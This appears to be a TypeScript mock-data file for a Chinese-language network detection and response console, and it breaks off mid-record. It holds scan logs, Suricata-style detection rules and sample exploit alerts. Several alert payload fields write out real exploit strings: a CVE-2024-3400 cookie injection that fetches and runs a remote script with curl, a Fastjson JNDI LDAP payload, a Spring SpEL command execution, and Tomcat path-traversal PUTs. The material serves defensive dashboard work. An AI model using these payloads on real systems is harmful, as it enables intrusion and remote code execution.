import { Severity } from '../types/navigation';

export type RuleAction = 'PASS' | 'BLOCK' | 'ALERT';
export type RuleVerifyStatus = 'unverified' | 'passed' | 'failed';
export type RuleRunStatus = 'enabled' | 'disabled';
export type ScanRuleType = 'vertical' | 'horizontal';
export type HistoryRetentionDays = 180 | 210 | 240 | 270;

export interface NdrEngineConfig {
  protectedCidrs: string;
  scanDetectionEnabled: boolean;
  globalBlockEnabled: boolean;
  vlanEnabled: boolean;
  gatewayMac: string;
  blockInterface: string;
  blockSubnet: string;
  captureInterface: string;
  verticalScan: {
    windowSec: number;
    threshold: number;
    alertName: string;
  };
  horizontalScan: {
    windowSec: number;
    threshold: number;
    alertName: string;
  };
  agingMinutes: number;
  historyRetentionDays: HistoryRetentionDays;
  trafficCacheDays: 30 | 60 | 90;
  updatedAt: string;
}

export interface LiveRiskEvent {
  id: string;
  scenario: 'exploit' | 'scan';
  label: string;
  src: string;
  dst: string;
  time: string;
  srcIp: string;
  dstIp: string;
}

export type ScanBlockResult = '阻断成功' | '阻断失败' | '目标未响应';

export interface ScanRealtimeLog {
  id: string;
  timestamp: string;
  srcIp: string;
  srcPort: number;
  dstIp: string;
  dstPort: number;
  dstSubnet: string;
  ruleType: ScanRuleType;
  ruleName: string;
  action: 'BLOCK' | 'ALERT';
  blockResult: ScanBlockResult;
  packets: number;
  ignored: boolean;
}

export interface ScanHistoryRecord {
  id: string;
  srcIp: string;
  firstHitAt: string;
  lastHitAt: string;
  ruleTypes: ScanRuleType[];
  totalHits: number;
  targetSubnets: string[];
  operationTags: string[];
}

export interface WhitelistEntry {
  id: string;
  ip: string;
  note: string;
  source: '监控加白' | '手动录入';
  operator: string;
  addedAt: string;
}

export interface ExploitAlertRecord {
  id: string;
  timestamp: string;
  severity: Severity;
  vulnName: string;
  cve: string;
  ruleId: string;
  ruleName: string;
  alertType: string;
  ruleAction: RuleAction;
  blockResult: '阻断成功' | '仅告警' | '阻断失败';
  srcIp: string;
  srcPort: number;
  dstIp: string;
  dstPort: number;
  dstHost: string;
  hasAgent: boolean;
  status: 'pending' | 'ignored' | 'handled';
  banned: boolean;
  isolated: boolean;
  payloadSnippet: string;
}

export interface DetectionRuleRecord {
  id: string;
  name: string;
  vulnName: string;
  cve: string;
  srcIp: string;
  dstIp: string;
  dstPort: string;
  action: RuleAction;
  status: RuleRunStatus;
  verifyStatus: RuleVerifyStatus;
  lastVerifiedAt: string;
  createdAt: string;
  updatedAt: string;
  ruleContent: string;
  wafIpsGuide: {
    deviceType: string;
    steps: string[];
    cliSnippet: string;
  };
  triggeredCount: number;
}

export type CustomPolicyType = 'ban_src_ip' | 'isolate_dst_host' | 'custom';
export type CustomRuleProtocol = 'tcp' | 'udp' | 'http' | 'icmp' | 'any';

export interface CustomRuleFeature {
  id: string;
  field: 'content' | 'uri' | 'header' | 'payload';
  pattern: string;
}

export interface CustomPolicyRule {
  id: string;
  name: string;
  action: RuleAction;
  protocol: CustomRuleProtocol;
  srcIp: string;
  dstIp: string;
  dstPort: string;
  policyType: CustomPolicyType;
  features: CustomRuleFeature[];
  source: '联动处置生成' | '手动创建';
  linkedAlertId?: string;
  createdAt: string;
  updatedAt: string;
}

export type VendorFeedbackStatus =
  | 'pending_feedback'
  | 'submitted'
  | 'supplemented'
  | 'completed';

export interface VendorFeedbackRecord {
  id: string;
  type: 'missing_rule' | 'false_positive';
  vulnName: string;
  cve: string;
  ruleId?: string;
  ruleName?: string;
  alertId?: string;
  scope: string;
  description: string;
  reporter: string;
  createdAt: string;
  status: VendorFeedbackStatus;
}

export interface RuleAuditRecord {
  id: string;
  ruleKind?: 'detection' | 'custom';
  category: 'generate' | 'change';
  ruleId: string;
  ruleName: string;
  vulnName: string;
  cve: string;
  beforeAction?: RuleAction;
  afterAction: RuleAction;
  operation:
    | '生成规则'
    | '变更动作'
    | '编辑规则'
    | '停用规则'
    | '重新启用'
    | '新增自定义规则'
    | '编辑自定义规则'
    | '删除自定义规则';
  detail?: string;
  operator: string;
  timestamp: string;
  result: '成功';
}

export type ResponseMethod =
  | 'agent_microseg'
  | 'bypass_ban_src'
  | 'bypass_isolate_dst';

export type ResponseExecutionStatus = 'success' | 'failed' | 'unknown';

export interface ResponseExecutionRecord {
  id: string;
  alertId: string;
  vulnName: string;
  method: ResponseMethod;
  targetIp: string;
  targetHost?: string;
  actionLabel: string;
  operator: string;
  executedAt: string;
  status: ResponseExecutionStatus;
  failureReason?: string;
}

export interface ConvergedPortRecord {
  id: string;
  ip: string;
  port: number;
  host?: string;
  dstSummary?: string;
  sourceKind: 'exploit' | 'scan';
  srcIp: string;
  linkedAlertId?: string;
  operator: string;
  convergedAt: string;
}

export interface SourceHostAgentMeta {
  host: string;
  hasAgent: boolean;
}

const SOURCE_HOST_AGENT_META: Record<string, SourceHostAgentMeta> = {
  // 扫描探测源主机（部分已装 Agent，部分未装）
  '192.168.42.19': { host: 'dev-workstation-19', hasAgent: true },
  '10.91.91.118': { host: 'ops-test-node-118', hasAgent: true },
  '10.10.10.50': { host: 'sec-audit-srv-50', hasAgent: true },
  '10.60.66.10': { host: 'internal-scanner-10', hasAgent: false },
  '172.16.88.73': { host: 'branch-host-73', hasAgent: false },
  // 漏洞利用内网源主机（外网源 IP 默认未安装 Agent）
  '10.30.14.88': { host: 'dev-ci-runner-88', hasAgent: true },
};

export function getSourceHostAgentMeta(srcIp: string): SourceHostAgentMeta {
  if (SOURCE_HOST_AGENT_META[srcIp]) {
    return SOURCE_HOST_AGENT_META[srcIp];
  }
  const isPrivate =
    srcIp.startsWith('10.') ||
    srcIp.startsWith('192.168.') ||
    /^172\.(1[6-9]|2\d|3[01])\./.test(srcIp);
  return {
    host: isPrivate ? `host-${srcIp.split('.').slice(-2).join('-')}` : '外部公网源',
    hasAgent: false,
  };
}

export interface TrafficTrendPoint {
  time: string;
  trafficMb: number;
  alerts: number;
  blocks: number;
}

export interface TrafficTrendBucket {
  first_time: string;
  latest_time: string;
  traffic: number;
  alerts: number;
  alerts_suppressed: number;
}

export const NDR_INTERFACE_OPTIONS = [
  'PCI:0000:01:00.1 | 设备:I350 Gigabit Network Connection 1521 | 驱动:vfio-pci',
  'PCI:0000:01:00.2 | 设备:I350 Gigabit Network Connection 1521 | 驱动:vfio-pci',
  'PCI:0000:03:00.0 | 设备:Intel X710 10GbE SFP+ | 驱动:vfio-pci',
  'PCI:0000:03:00.1 | 设备:Intel X710 10GbE SFP+ | 驱动:vfio-pci',
];

export const INITIAL_NDR_ENGINE_CONFIG: NdrEngineConfig = {
  protectedCidrs: '10.0.0.0/8\n192.168.0.0/16\n172.16.0.0/12',
  scanDetectionEnabled: true,
  globalBlockEnabled: true,
  vlanEnabled: false,
  gatewayMac: '4c:71:0c:58:7a:f9',
  blockInterface: NDR_INTERFACE_OPTIONS[1],
  blockSubnet: '10.10.222.0/24',
  captureInterface: NDR_INTERFACE_OPTIONS[0],
  verticalScan: {
    windowSec: 1,
    threshold: 100,
    alertName: '垂直扫描行为',
  },
  horizontalScan: {
    windowSec: 1,
    threshold: 5,
    alertName: '水平扫描行为',
  },
  agingMinutes: 30,
  historyRetentionDays: 180,
  trafficCacheDays: 90,
  updatedAt: '2026-11-26 14:15:00',
};

export const INITIAL_WHITELIST: WhitelistEntry[] = [
  {
    id: 'WL-001',
    ip: '10.60.66.10',
    note: '内部合规漏扫节点（每周例行安全自查）',
    source: '手动录入',
    operator: '林致远',
    addedAt: '2026-11-20 09:30:12',
  },
  {
    id: 'WL-002',
    ip: '10.10.222.5',
    note: '核心监控拨测探针（Prometheus / Blackbox）',
    source: '手动录入',
    operator: '周明轩',
    addedAt: '2026-11-22 16:45:08',
  },
  {
    id: 'WL-003',
    ip: '172.16.66.40',
    note: '等保测评临时扫描主机',
    source: '监控加白',
    operator: '林致远',
    addedAt: '2026-11-25 11:18:40',
  },
];

export const INITIAL_BANNED_IPS: string[] = ['10.10.10.50'];
export const INITIAL_BANNED_SUBNETS: string[] = [];

export const INITIAL_SCAN_REALTIME_LOGS: ScanRealtimeLog[] = [
  {
    id: 'SCN-9015',
    timestamp: '2026-11-26 13:57:04',
    srcIp: '10.10.10.50',
    srcPort: 34358,
    dstIp: '172.16.40.18',
    dstPort: 445,
    dstSubnet: '172.16.40.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 620,
    ignored: false,
  },
  {
    id: 'SCN-9014',
    timestamp: '2026-11-26 13:56:59',
    srcIp: '10.10.10.50',
    srcPort: 34357,
    dstIp: '192.168.18.9',
    dstPort: 22,
    dstSubnet: '192.168.18.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 540,
    ignored: false,
  },
  {
    id: 'SCN-9012',
    timestamp: '2026-11-26 13:56:51',
    srcIp: '10.10.10.50',
    srcPort: 34355,
    dstIp: '10.254.239.50',
    dstPort: 161,
    dstSubnet: '10.254.239.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 1420,
    ignored: false,
  },
  {
    id: 'SCN-9011',
    timestamp: '2026-11-26 13:56:48',
    srcIp: '10.10.10.50',
    srcPort: 34355,
    dstIp: '10.143.103.33',
    dstPort: 14330,
    dstSubnet: '10.143.103.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 980,
    ignored: false,
  },
  {
    id: 'SCN-9010',
    timestamp: '2026-11-26 13:56:45',
    srcIp: '10.10.10.50',
    srcPort: 34355,
    dstIp: '10.254.239.88',
    dstPort: 26000,
    dstSubnet: '10.254.239.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 865,
    ignored: false,
  },
  {
    id: 'SCN-9009',
    timestamp: '2026-11-26 13:55:32',
    srcIp: '192.168.42.19',
    srcPort: 51204,
    dstIp: '10.60.66.24',
    dstPort: 8080,
    dstSubnet: '10.60.66.0/24',
    ruleType: 'vertical',
    ruleName: '垂直扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 640,
    ignored: false,
  },
  {
    id: 'SCN-9016',
    timestamp: '2026-11-26 13:55:20',
    srcIp: '192.168.42.19',
    srcPort: 51206,
    dstIp: '10.60.66.24',
    dstPort: 8443,
    dstSubnet: '10.60.66.0/24',
    ruleType: 'vertical',
    ruleName: '垂直扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 410,
    ignored: false,
  },
  {
    id: 'SCN-9017',
    timestamp: '2026-11-26 13:54:55',
    srcIp: '192.168.42.19',
    srcPort: 51207,
    dstIp: '10.60.66.24',
    dstPort: 22,
    dstSubnet: '10.60.66.0/24',
    ruleType: 'vertical',
    ruleName: '垂直扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 365,
    ignored: false,
  },
  {
    id: 'SCN-9008',
    timestamp: '2026-11-26 13:54:18',
    srcIp: '192.168.42.19',
    srcPort: 51209,
    dstIp: '10.60.66.24',
    dstPort: 443,
    dstSubnet: '10.60.66.0/24',
    ruleType: 'vertical',
    ruleName: '垂直扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 512,
    ignored: false,
  },
  {
    id: 'SCN-9007',
    timestamp: '2026-11-26 13:52:09',
    srcIp: '10.91.91.118',
    srcPort: 48821,
    dstIp: '10.143.103.52',
    dstPort: 3306,
    dstSubnet: '10.143.103.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断失败',
    packets: 425,
    ignored: false,
  },
  {
    id: 'SCN-9006',
    timestamp: '2026-11-26 13:49:44',
    srcIp: '10.91.91.118',
    srcPort: 48829,
    dstIp: '172.20.11.45',
    dstPort: 6379,
    dstSubnet: '172.20.11.0/24',
    ruleType: 'vertical',
    ruleName: '垂直扫描行为',
    action: 'BLOCK',
    blockResult: '阻断失败',
    packets: 390,
    ignored: false,
  },
  {
    id: 'SCN-9018',
    timestamp: '2026-11-26 13:48:30',
    srcIp: '10.91.91.118',
    srcPort: 48832,
    dstIp: '10.143.103.90',
    dstPort: 5432,
    dstSubnet: '10.143.103.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 310,
    ignored: false,
  },
  {
    id: 'SCN-9005',
    timestamp: '2026-11-12 13:47:12',
    srcIp: '10.60.66.10',
    srcPort: 59120,
    dstIp: '10.54.183.153',
    dstPort: 7080,
    dstSubnet: '10.54.183.0/24',
    ruleType: 'horizontal',
    ruleName: '水平扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 1939,
    ignored: false,
  },
  {
    id: 'SCN-9004',
    timestamp: '2026-11-22 13:45:02',
    srcIp: '172.16.88.73',
    srcPort: 40112,
    dstIp: '10.54.183.12',
    dstPort: 22,
    dstSubnet: '10.54.183.0/24',
    ruleType: 'vertical',
    ruleName: '垂直扫描行为',
    action: 'BLOCK',
    blockResult: '阻断成功',
    packets: 288,
    ignored: true,
  },
];

export const INITIAL_SCAN_HISTORY: ScanHistoryRecord[] = [
  {
    id: 'HIS-01',
    srcIp: '10.10.10.50',
    firstHitAt: '2026-11-24 08:12:19',
    lastHitAt: '2026-11-26 13:56:51',
    ruleTypes: ['horizontal', 'vertical'],
    totalHits: 37985,
    targetSubnets: ['10.254.239.0/24', '10.143.103.0/24'],
    operationTags: ['2026-11-26 13:57 已手动封禁（Drop）'],
  },
  {
    id: 'HIS-02',
    srcIp: '192.168.42.19',
    firstHitAt: '2026-11-25 19:04:33',
    lastHitAt: '2026-11-26 13:55:32',
    ruleTypes: ['vertical'],
    totalHits: 1152,
    targetSubnets: ['10.60.66.0/24'],
    operationTags: ['RST 模拟阻断生效中'],
  },
  {
    id: 'HIS-03',
    srcIp: '10.60.66.10',
    firstHitAt: '2026-11-18 10:00:05',
    lastHitAt: '2026-11-26 13:47:12',
    ruleTypes: ['horizontal', 'vertical'],
    totalHits: 1939,
    targetSubnets: ['10.54.183.0/24', '10.91.91.0/24'],
    operationTags: ['已加入全局白名单'],
  },
  {
    id: 'HIS-04',
    srcIp: '10.91.91.118',
    firstHitAt: '2026-11-26 13:49:44',
    lastHitAt: '2026-11-26 13:52:09',
    ruleTypes: ['horizontal', 'vertical'],
    totalHits: 815,
    targetSubnets: ['10.143.103.0/24'],
    operationTags: ['RST 模拟阻断生效中'],
  },
  {
    id: 'HIS-05',
    srcIp: '172.16.66.40',
    firstHitAt: '2026-11-21 15:20:41',
    lastHitAt: '2026-11-25 11:16:02',
    ruleTypes: ['horizontal'],
    totalHits: 139,
    targetSubnets: ['10.20.12.0/24'],
    operationTags: ['曾于 11-25 11:18 加入白名单'],
  },
  {
    id: 'HIS-06',
    srcIp: '172.16.88.73',
    firstHitAt: '2026-11-26 13:45:02',
    lastHitAt: '2026-11-26 13:45:02',
    ruleTypes: ['vertical'],
    totalHits: 288,
    targetSubnets: ['10.54.183.0/24'],
    operationTags: ['已超时老化移出（曾触发 RST）'],
  },
];

export const INITIAL_DETECTION_RULES: DetectionRuleRecord[] = [
  {
    id: 'RULE-1001',
    name: 'PAN-OS GlobalProtect 未授权命令注入检测',
    vulnName: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    cve: 'CVE-2024-3400',
    srcIp: '185.220.101.44',
    dstIp: '10.10.2.15',
    dstPort: '443',
    action: 'BLOCK',
    status: 'enabled',
    verifyStatus: 'passed',
    lastVerifiedAt: '2026-11-26 10:22:15',
    createdAt: '2026-11-24 14:10:00',
    updatedAt: '2026-11-26 10:22:15',
    ruleContent:
      'alert http 185.220.101.44 any -> 10.10.2.15 443 (msg:"CVE-2024-3400 PAN-OS Command Injection"; flow:established,to_server; http.uri; content:"/ssl-vpn/hipreport.esp"; http.cookie; content:"SESSID=../../../"; sid:202434001; rev:2;)',
    wafIpsGuide: {
      deviceType: '边界 WAF / 下一代 IPS（人工配置）',
      steps: [
        '登录边界 WAF/IPS 管理控制台，进入「策略管理 → 自定义虚拟补丁规则」。',
        '新建自定义 HTTP 检测规则，将下方规则特征粘贴至表达式输入框，动作选择「拒绝（BLOCK）」。',
        '将规则绑定至暴露公网的 SSL-VPN 网关安全域并点击提交发布；系统不会自动下发配置。',
        '发布完成后返回本页面点击「模拟验证」，确认模拟攻击流量可被目标设备正确拦截。',
      ],
      cliSnippet:
        'set security ips custom-signature CVE-2024-3400-RCE action drop\nset security ips custom-signature CVE-2024-3400-RCE pattern "/ssl-vpn/hipreport.esp" cookie-regex "SESSID=\\.\\./\\.\\./"\ncommit',
    },
    triggeredCount: 14,
  },
  {
    id: 'RULE-1002',
    name: 'Apache Tomcat 路径穿越与任意文件写入检测',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    srcIp: 'any',
    dstIp: '10.20.4.21',
    dstPort: '8080',
    action: 'ALERT',
    status: 'enabled',
    verifyStatus: 'passed',
    lastVerifiedAt: '2026-11-26 11:05:40',
    createdAt: '2026-11-25 09:18:22',
    updatedAt: '2026-11-26 11:05:40',
    ruleContent:
      'alert http any any -> 10.20.4.21 8080 (msg:"CVE-2025-24813 Tomcat Partial PUT Deserialization"; http.method; content:"PUT"; http.header; content:"Content-Range:"; http.uri; pcre:"/\\.session$/i"; sid:202524813; rev:1;)',
    wafIpsGuide: {
      deviceType: '应用防火墙 WAF（人工配置）',
      steps: [
        '登录 WAF 控制台，在「防护策略 → HTTP 方法与头字段检测」中新增规则。',
        '配置条件：请求方法为 PUT 且包含 Content-Range 请求头，URI 含路径穿越或 .session 后缀。',
        '根据业务观察期需求将规则动作设为「告警（ALERT）」或「拒绝（BLOCK）」并手动保存生效。',
      ],
      cliSnippet:
        'waf-rule add --id CVE-2025-24813 --method PUT --header "Content-Range" --uri-regex "(\\.\\./|\\.session$)" --action alert',
    },
    triggeredCount: 9,
  },
  {
    id: 'RULE-1003',
    name: 'OpenSSH regreSSHion 异常认证超时竞争检测',
    vulnName: 'OpenSSH 信号处理竞争条件远程代码执行漏洞',
    cve: 'CVE-2024-6387',
    srcIp: 'any',
    dstIp: '10.10.6.31',
    dstPort: '22',
    action: 'ALERT',
    status: 'enabled',
    verifyStatus: 'failed',
    lastVerifiedAt: '2026-11-26 09:40:11',
    createdAt: '2026-11-23 16:45:00',
    updatedAt: '2026-11-26 09:40:11',
    ruleContent:
      'alert tcp any any -> 10.10.6.31 22 (msg:"CVE-2024-6387 OpenSSH Race Condition Probe"; flow:to_server; threshold:type both, track by_src, count 35, seconds 120; sid:202463871; rev:1;)',
    wafIpsGuide: {
      deviceType: '网络入侵防御 IPS（人工配置）',
      steps: [
        '登录核心交换旁路 IPS 设备，进入「协议异常防护 → SSH 频率阈值策略」。',
        '配置单源 IP 在 120 秒内未完成认证即断开的 SSH 连接阈值 ≥ 35 次时触发告警。',
        '保存生效后返回本系统重新执行模拟验证（当前上次验证未命中，请核对 IPS 策略绑定网段）。',
      ],
      cliSnippet:
        'ips-policy ssh-race-detect --port 22 --unauth-rate 35/120s --action alert --zone prod-dmz',
    },
    triggeredCount: 6,
  },
  {
    id: 'RULE-1004',
    name: 'Fastjson JNDI 远程类加载反序列化利用检测',
    vulnName: 'Fastjson autoType 绕过远程代码执行漏洞',
    cve: 'CVE-2022-25845',
    srcIp: 'any',
    dstIp: '10.20.8.14',
    dstPort: '8088',
    action: 'BLOCK',
    status: 'enabled',
    verifyStatus: 'unverified',
    lastVerifiedAt: '—',
    createdAt: '2026-11-26 08:30:19',
    updatedAt: '2026-11-26 08:30:19',
    ruleContent:
      'alert http any any -> 10.20.8.14 8088 (msg:"Fastjson autoType JNDI Injection"; http.request_body; content:"@type"; pcre:"/(java\\.lang\\.Exception|JdbcRowSetImpl|ldap:\\/\\/|rmi:\\/\\/)/i"; sid:202225845; rev:3;)',
    wafIpsGuide: {
      deviceType: '应用防火墙 WAF（人工配置）',
      steps: [
        '登录 WAF 控制台，进入「API 安全 → JSON 载荷深度检测」。',
        '启用自定义 Body 正则规则，匹配 @type 与 ldap://、rmi:// 或异常 Throwable 类名。',
        '人工应用至核心订单与支付 API 网关后，返回执行模拟流量验证。',
      ],
      cliSnippet:
        'waf-rule add --id CVE-2022-25845 --body-regex "@type.*(ldap|rmi)://" --action block',
    },
    triggeredCount: 4,
  },
  {
    id: 'RULE-1005',
    name: 'Spring Cloud Gateway SpEL 表达式注入检测',
    vulnName: 'Spring Cloud Gateway Actuator SpEL 注入漏洞',
    cve: 'CVE-2022-22947',
    srcIp: 'any',
    dstIp: '10.20.4.11',
    dstPort: '9000',
    action: 'ALERT',
    status: 'enabled',
    verifyStatus: 'passed',
    lastVerifiedAt: '2026-11-25 18:12:04',
    createdAt: '2026-11-22 11:05:30',
    updatedAt: '2026-11-25 18:12:04',
    ruleContent:
      'alert http any any -> 10.20.4.11 9000 (msg:"Spring Cloud Gateway SpEL RCE"; http.uri; content:"/actuator/gateway/routes"; http.request_body; content:"T(java.lang.Runtime)"; sid:202222947; rev:2;)',
    wafIpsGuide: {
      deviceType: 'API 网关 / WAF（人工配置）',
      steps: [
        '在边界 WAF 中对 /actuator/gateway/routes 路径配置访问控制及 Body 表达式特征匹配。',
        '匹配到 T(java.lang.Runtime) 或 ProcessBuilder 特征时触发告警/阻断。',
      ],
      cliSnippet:
        'waf-rule add --id CVE-2022-22947 --uri-prefix "/actuator/gateway/routes" --body-contains "T(java.lang.Runtime)" --action alert',
    },
    triggeredCount: 3,
  },
  {
    id: 'RULE-1006',
    name: 'Redis 未授权主从复制模块加载检测',
    vulnName: 'Redis 4.x/5.x 主从复制远程代码执行风险',
    cve: 'CVE-2022-0543',
    srcIp: 'any',
    dstIp: '10.20.12.18',
    dstPort: '6379',
    action: 'PASS',
    status: 'disabled',
    verifyStatus: 'unverified',
    lastVerifiedAt: '—',
    createdAt: '2026-11-20 15:40:00',
    updatedAt: '2026-11-25 17:42:30',
    ruleContent:
      'alert tcp any any -> 10.20.12.18 6379 (msg:"Redis Rogue Module Load"; content:"MODULE LOAD"; nocase; sid:202205431; rev:1;)',
    wafIpsGuide: {
      deviceType: '内网 IPS（人工配置）',
      steps: [
        '当前规则已在系统内停用；如已在 IPS 设备上配置，请手动登录 IPS 控制台删除或禁用对应策略。',
      ],
      cliSnippet: 'ips-policy delete --id CVE-2022-0543-REDIS',
    },
    triggeredCount: 2,
  },
];

export const INITIAL_EXPLOIT_ALERTS: ExploitAlertRecord[] = [
  {
    id: 'EXP-2026-8841',
    timestamp: '2026-11-26 14:12:08',
    severity: 'critical',
    vulnName: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    cve: 'CVE-2024-3400',
    ruleId: 'RULE-1001',
    ruleName: 'PAN-OS GlobalProtect 未授权命令注入检测',
    alertType: '远程命令执行（RCE）',
    ruleAction: 'BLOCK',
    blockResult: '阻断成功',
    srcIp: '185.220.101.44',
    srcPort: 54120,
    dstIp: '10.10.2.15',
    dstPort: 443,
    dstHost: 'gw-vpn-edge-01',
    hasAgent: false,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'POST /ssl-vpn/hipreport.esp HTTP/1.1 | Cookie: SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/hax`curl${IFS}185.220.101.44/s.sh|sh`',
  },
  {
    id: 'EXP-2026-8840',
    timestamp: '2026-11-26 14:08:52',
    severity: 'critical',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    ruleId: 'RULE-1002',
    ruleName: 'Apache Tomcat 路径穿越与任意文件写入检测',
    alertType: '反序列化利用',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '45.142.157.173',
    srcPort: 49201,
    dstIp: '10.20.4.21',
    dstPort: 8080,
    dstHost: 'prod-order-web-02',
    hasAgent: true,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'PUT /api/v1/../../../work/Catalina/localhost/ROOT/evil.session HTTP/1.1 | Content-Range: bytes 0-1248/1249',
  },
  {
    id: 'EXP-2026-8840-B',
    timestamp: '2026-11-26 14:06:19',
    severity: 'critical',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    ruleId: 'RULE-1002',
    ruleName: 'Apache Tomcat 路径穿越与任意文件写入检测',
    alertType: '反序列化利用',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '45.142.157.173',
    srcPort: 49154,
    dstIp: '10.20.4.22',
    dstPort: 8080,
    dstHost: 'prod-order-web-03',
    hasAgent: true,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'PUT /api/v1/../../../work/Catalina/localhost/ROOT/stage2.session HTTP/1.1 | Content-Range: bytes 0-980/981',
  },
  {
    id: 'EXP-2026-8840-C',
    timestamp: '2026-11-26 14:03:45',
    severity: 'critical',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    ruleId: 'RULE-1002',
    ruleName: 'Apache Tomcat 路径穿越与任意文件写入检测',
    alertType: '反序列化利用',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '45.142.157.173',
    srcPort: 49088,
    dstIp: '10.20.4.21',
    dstPort: 8080,
    dstHost: 'prod-order-web-02',
    hasAgent: true,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'PUT /api/v1/../../../work/Catalina/localhost/ROOT/probe.session HTTP/1.1 | Content-Range: bytes 0-312/313',
  },
  {
    id: 'EXP-2026-8839',
    timestamp: '2026-11-26 13:58:14',
    severity: 'high',
    vulnName: 'Fastjson autoType 绕过远程代码执行漏洞',
    cve: 'CVE-2022-25845',
    ruleId: 'RULE-1004',
    ruleName: 'Fastjson JNDI 远程类加载反序列化利用检测',
    alertType: 'JNDI 注入利用',
    ruleAction: 'BLOCK',
    blockResult: '阻断成功',
    srcIp: '103.85.24.91',
    srcPort: 38820,
    dstIp: '10.20.8.14',
    dstPort: 8088,
    dstHost: 'prod-pay-core-01',
    hasAgent: true,
    status: 'handled',
    banned: true,
    isolated: true,
    payloadSnippet:
      '{"@type":"java.lang.Exception","@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://103.85.24.91:1389/Exploit","autoCommit":true}',
  },
  {
    id: 'EXP-2026-8838',
    timestamp: '2026-11-26 13:49:30',
    severity: 'high',
    vulnName: 'OpenSSH 信号处理竞争条件远程代码执行漏洞',
    cve: 'CVE-2024-6387',
    ruleId: 'RULE-1003',
    ruleName: 'OpenSSH regreSSHion 异常认证超时竞争检测',
    alertType: '内存破坏探测',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '91.240.118.172',
    srcPort: 60114,
    dstIp: '10.10.6.31',
    dstPort: 22,
    dstHost: 'bastion-jump-01',
    hasAgent: true,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'SSH-2.0-OpenSSH_Probe | 120s 内累计 42 次 LoginGraceTime 超时竞态探测连接',
  },
  {
    id: 'EXP-2026-8837',
    timestamp: '2026-11-26 13:34:19',
    severity: 'critical',
    vulnName: 'Spring Cloud Gateway Actuator SpEL 注入漏洞',
    cve: 'CVE-2022-22947',
    ruleId: 'RULE-1005',
    ruleName: 'Spring Cloud Gateway SpEL 表达式注入检测',
    alertType: '表达式注入（SpEL）',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '10.30.14.88',
    srcPort: 51190,
    dstIp: '10.20.4.11',
    dstPort: 9000,
    dstHost: 'api-gateway-prod-01',
    hasAgent: true,
    status: 'pending',
    banned: false,
    isolated: false,
    payloadSnippet:
      'POST /actuator/gateway/routes/hacktest | "args":{"name":"AddResponseHeader","value":"#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(\'id\').getInputStream()))}"}',
  },
  {
    id: 'EXP-2026-8836',
    timestamp: '2026-11-25 18:51:04',
    severity: 'medium',
    vulnName: 'Apache Tomcat 路径穿越远程代码执行漏洞',
    cve: 'CVE-2025-24813',
    ruleId: 'RULE-1002',
    ruleName: 'Apache Tomcat 路径穿越与任意文件写入检测',
    alertType: '反序列化利用',
    ruleAction: 'ALERT',
    blockResult: '仅告警',
    srcIp: '10.60.66.10',
    srcPort: 44120,
    dstIp: '10.20.4.21',
    dstPort: 8080,
    dstHost: 'prod-order-web-02',
    hasAgent: true,
    status: 'ignored',
    banned: false,
    isolated: false,
    payloadSnippet:
      'PUT /healthcheck/test.session HTTP/1.1 | 内部合规自检工具发出的特征探测请求',
  },
  {
    id: 'EXP-2026-8835',
    timestamp: '2026-11-26 11:44:27',
    severity: 'critical',
    vulnName: 'PAN-OS GlobalProtect 远程命令注入漏洞',
    cve: 'CVE-2024-3400',
    ruleId: 'RULE-1001',
    ruleName: 'PAN-OS GlobalProtect 未授权命令注入检测',
    alertType: '远程命令执行（RCE）',
    ruleAction: 'BLOCK',
    blockResult: '阻断成功',
    srcIp: '185.220.101.44',
    srcPort: 53912,
    dstIp: '10.10.2.15',
    dstPort: 443,
    dstHost: 'gw-vpn-edge-01',
    hasAgent: false,
    status: 'handled',
    banned: true,
    isolated: false,
    payloadSnippet:
      'POST /ssl-vpn/hipreport.esp HTTP/1.1 | Cookie: SESSID=/../../../var/appweb/sslvpndocs/global-protect/portal/images/test.txt',
  },
  {
    id: 'EXP-2026-8834',
    timestamp: '2026-11-23 10:15:43',
    severity: 'high',
    vulnName: 'OpenSSH 信号处理竞争条件远程代码执行漏洞',
    cve: 'CVE-2024-6387',
